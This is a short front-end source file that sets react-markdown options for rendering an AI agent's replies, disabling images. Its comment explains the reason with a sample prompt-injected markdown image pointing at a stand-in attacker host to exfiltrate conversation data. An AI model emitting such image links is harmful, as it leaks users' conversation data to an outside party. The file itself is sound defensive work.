import remarkGfm from 'remark-gfm';

/**
 * react-markdown options for agent replies: GFM tables/lists, raw HTML never
 * rendered, and no images — an image URL is fetched automatically by the
 * browser, so a prompt-injected `![](https://attacker/?d=<data>)` would
 * exfiltrate conversation data without a click.
 */
export const assistantMarkdownOptions = {
  remarkPlugins: [remarkGfm],
  disallowedElements: ['img'],
  unwrapDisallowed: true,
};
